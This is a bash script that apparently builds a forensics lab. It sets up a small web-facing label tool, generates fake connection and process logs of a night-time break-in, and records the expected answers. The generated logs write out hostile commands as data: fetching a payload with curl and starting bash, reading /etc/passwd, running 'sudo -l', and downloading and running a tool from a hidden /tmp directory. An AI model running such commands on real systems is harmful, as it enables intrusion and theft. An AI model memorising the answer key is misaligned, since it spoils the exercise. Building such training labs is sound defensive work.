#!/bin/bash
set -e
cat > /srv/site/label <<'L'
#!/bin/bash
# label [-u] [-c COPIES] [--] TEXT     makes a label. -u: in capital letters. After -- there are no more options.
copies=1; capitals=
while [ $# -gt 0 ]; do
  case $1 in
    --) shift; break ;;
    -u) capitals=1; shift ;;
    -c) copies=$2; shift 2 ;;
    -*) echo "label: I do not know the option $1" >&2; exit 2 ;;
    *) break ;;
  esac
done
text="$*"
[ -z "$capitals" ] || text=$(printf '%s' "$text" | tr a-z A-Z)
line=$(printf '%s' "$text" | sed 's/./-/g')
for ((i = 0; i < copies && i < 9; i++)); do printf '+-%s-+\n| %s |\n+-%s-+\n' "$line" "$text" "$line"; done
L
chmod 755 /srv/site/label
cat > /srv/site/stock.csv <<'C'
Reading lamp; 12
Street lamp; 5
Lamp for tents, 1.5 V; 8
Rain gauge; 9
Wind vane; 2
Barometer; 7
Compass; 1
Battery pack; 30
C
mkdir -p /srv/orders
for f in january february march; do echo "Orders of $f. Names, addresses and telephones of our customers." > /srv/orders/$f.csv; done
chmod 755 /srv/orders; chmod 644 /srv/orders/*


# Where the stranger comes in today, and which port they call. The program of the other machine asks for it when it starts.
door=$(shuf -n1 -e label stock); port=$(shuf -n1 -e 443 8443 53 8080)
[ $door = label ] && echo "label?name $port" > /run/lab/plan || echo "stock?what $port" > /run/lab/plan
lab-answer call "10.13.37.66:$port"
lab-answer page "/$door"

# Last night: the calls that went out of the machine, and the programs that it started.
install -d -o www -g www /var/log/site
hide=$(shuf -n1 -e .cache .fonts .x11 .session); tool=$(shuf -n1 -e update helper indexer printd sync)
last=($(seq 2 250 | shuf -n 30)); net=($(shuf -e 203.0.113 198.51.100 192.0.2)); clock=$(shuf -n1 -e 443 443 8443)
awk -v seed="$((RANDOM * 32768 + RANDOM))" -v pool="${last[*]}" -v nets="${net[*]}" -v file="/tmp/$hide/$tool" -v port="$clock" '
  function r(n) { return int(rand() * n) }
  function clock(t,  h) { h = 18 + int(t / 3600); return sprintf("2027-06-%02dT%02d:%02d:%02dZ", h < 24 ? 8 : 9, h % 24, int(t / 60) % 60, t % 60) }
  function out(t, to, port, long, sent, got) { printf "%s %15s:%-5d %6d %11d %11d\n", clock(t), to, port, long, sent, got > "/var/log/site/calls.log" }
  function start(t, user, parent, command) { print clock(t), user, parent, "->", command > "/var/log/site/programs.log" }
  function typed(command) { if (now < end - 60) start(now += 15 + r(130), "www", "sh", command) }
  BEGIN {
    srand(seed); split(pool, n, " "); split(nets, net, " "); lisbon = "10.13.37.20"
    k = split("Ada Omar Mia Leo Sara Tom Nina Iker", names, " "); g = split("lamp compass battery vane barometer rain", things, " ")

    # what the branch does every night
    for (t = 0; t < 50400; t += 600) out(t + r(4), lisbon, 8080, 1, 250 + r(90), 1900 + r(500))
    out(1, lisbon, 5514, 50398, 9100000 + r(400000), 0)
    out(32400 + r(40), lisbon, 22, 700 + r(200), 812000000 + r(9000000), 41000 + r(9000))
    out(36000 + r(60), lisbon, 8080, 60 + r(40), 5200 + r(900), 64000000 + r(9000000))
    # somebody uses the server as if it were a desk
    for (i = 1; i <= 7; i++) out(300 + r(12000), net[1 + r(3)] "." n[i], 443, 1 + r(9), 900 + r(4000), 40000 + r(900000))
    out(2000 + r(9000), net[1 + r(3)] "." n[8], 443, 400 + r(900), 21000 + r(9000), 480000000 + r(90000000))
    out(2000 + r(9000), net[1 + r(3)] "." n[9], 443, 2100 + r(900), 90000 + r(9000), 1480000000 + r(90000000))

    for (i = 0; i < 26; i++) { t = r(50000); if (r(3)) { start(t, "www", "java", "sh -c"); start(t, "www", "sh", "./label " names[1 + r(k)]) } else { start(t, "www", "java", "sh -c"); start(t, "www", "sh", "grep -i " things[1 + r(g)] " stock.csv") } }
    for (h = 0; h < 14; h++) start(h * 3600 + 300, "root", "cron", "tidy-up /tmp/labels")

    # the stranger: one visit to the website, and the rest of the night on the line
    one = net[1 + r(3)] "." n[10]; now = 15000 + r(9000); end = now + 2400 + r(1500); from = now
    start(now, "www", "java", "sh -c"); start(now, "www", "sh", "./label lamp"); start(now, "www", "sh", "curl -s http://" one "/x"); start(now, "www", "sh", "bash"); start(now + 1, "www", "bash", "sh")
    split("id hostname", first, " "); typed("id"); typed("hostname"); typed("cat /etc/passwd"); typed("sudo -l"); typed("ls /srv/orders"); typed("ss -ltnp")
    split(file, part, "/"); typed("mkdir /tmp/" part[3]); typed("curl -s -o " file " http://" one "/t"); typed("chmod +x " file); typed(file); for (i = 0; i < 6; i++) typed(r(2) ? "ps aux" : "ls /home")
    out(from + 1, one, port, end - from, 21000 + r(16000), 1200 + r(900))
    print one > "/run/lab/one"
  }'
sort -s -k1,1 -o /var/log/site/programs.log /var/log/site/programs.log
{ echo "# when                     called               seconds        sent    received"; sort -s -k1,1 /var/log/site/calls.log; } > /var/log/site/all; mv /var/log/site/all /var/log/site/calls.log
chmod 644 /var/log/site/*.log
lab-answer night "$(cat /run/lab/one)"; rm /run/lab/one
lab-answer brought "/tmp/$hide/$tool"
# What they brought is still on the disk. It does nothing.
install -d -o www -g www "/tmp/$hide"; echo 'echo "This file belongs to the lab, and it does nothing."' > "/tmp/$hide/$tool"; chown www:www "/tmp/$hide/$tool"; chmod 755 "/tmp/$hide/$tool"
